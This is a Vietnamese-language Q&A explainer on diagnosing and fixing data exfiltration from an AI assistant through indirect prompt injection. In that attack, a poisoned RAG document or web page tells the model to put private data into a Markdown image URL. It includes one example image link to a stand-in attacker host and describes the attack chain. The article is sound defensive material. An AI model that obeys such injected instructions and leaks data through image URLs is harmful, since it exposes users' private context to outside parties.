---
title: "Câu trả lời của trợ lý AI chứa ảnh Markdown trỏ tới domain lạ: chuyện gì đang xảy ra và xử lý thế nào?"
level: senior
access: pro
order: 90
tags: [prompt-injection, exfiltration, csp, rag, incident]
posts: [prompt-injection-va-bao-mat-ung-dung-llm]
related: [prompt-injection-what-and-why, llm-tool-calling-least-privilege]
---

## Trả lời ngắn

Gần như chắc là **rò rỉ dữ liệu qua prompt injection gián tiếp**: một tài liệu hoặc trang web model đọc chứa chỉ dẫn bảo model **gắn dữ liệu vào URL ảnh** (`![](https://attacker.example/p?d=...)`). **Trình duyệt tự tải ảnh** là dữ liệu đã đi ra ngoài, **không cần tool nào**. Trước mắt: gỡ nguồn, chặn domain, tắt render ảnh; sửa gốc bằng **CSP `img-src`**, **bộ lọc Markdown theo allowlist** và **lọc quyền RAG**.

## 1. Chẩn đoán thế nào?

- Tìm **điểm chung** của các câu trả lời bị ảnh hưởng: cùng một tài liệu RAG, trang web, hay email.
- **Giải mã tham số** trong URL (thường base64) để biết dữ liệu nào đã lộ.
- **Log proxy**: request GET từ trình duyệt người dùng tới domain đó.

## 2. 15 phút đầu làm gì?

1. **Gỡ tài liệu** khỏi index, **chặn domain** ở proxy.
2. **Tắt render ảnh Markdown** (hoặc chỉ cho domain nội bộ).
3. **Báo sự cố bảo mật** theo quy trình, **giữ log** làm bằng chứng.

## 3. Sửa gốc gồm gì?

- **CSP `img-src 'self'`** (và domain CDN của bạn); bỏ hoặc thay link ngoài allowlist **trước khi render**.
- **Kiểm nguồn tài liệu** trước khi index; PDF người dùng tải lên là **nội dung không tin cậy**.
- **Lọc quyền RAG** theo người hỏi trước khi đưa vào context: có bị lừa cũng chỉ lộ thứ người hỏi được xem.
- **Test injection gián tiếp** trong CI.

## 4. Ba điều kiện của rò rỉ là gì?

| Điều kiện | Ở đây |
|---|---|
| Dữ liệu riêng tư trong context | Kết quả RAG, lịch sử chat |
| Nội dung không tin cậy | Tài liệu/trang web chứa chỉ dẫn độc |
| Kênh ra ngoài | URL ảnh Markdown được trình duyệt tải |

Cắt **một** trong ba là chặn được; kênh ảnh là chỗ rẻ nhất để cắt.

## Tóm tắt

- Prompt injection gián tiếp + URL ảnh = dữ liệu tự đi ra ngoài.
- Gỡ nguồn, chặn domain, tắt render ảnh trước.
- CSP `img-src`, allowlist Markdown, lọc quyền RAG.
- Cắt một trong ba điều kiện: dữ liệu riêng, nội dung lạ, kênh ra.

## Câu hỏi nối tiếp

- **Chỉ hiển thị text thuần thì hết rủi ro chưa?** Hết kênh ảnh, còn link người dùng có thể bấm và tool gửi ra ngoài.
- **Dặn model "không bao giờ chèn ảnh ngoài" có đủ không?** Không: chỉ dẫn độc trong tài liệu có thể thắng; phải chặn ở tầng render.
- **Bẫy:** "Không có tool gửi mạng thì không lộ dữ liệu." Trình duyệt tải ảnh chính là kênh gửi.

::::deep[Vì sao lọc Markdown phải chạy phía server]
Lọc ở client (sanitize trước khi render) vẫn cần, nhưng nếu câu trả lời được lưu rồi hiển thị ở nơi khác (email tóm tắt, app mobile, export PDF) thì mỗi nơi phải lọc lại. Lọc phía server một lần trước khi lưu và trả về (allowlist domain ảnh, bỏ link lạ hoặc biến thành text), cộng CSP ở trình duyệt làm lớp thứ hai, che được mọi nơi hiển thị.
::::
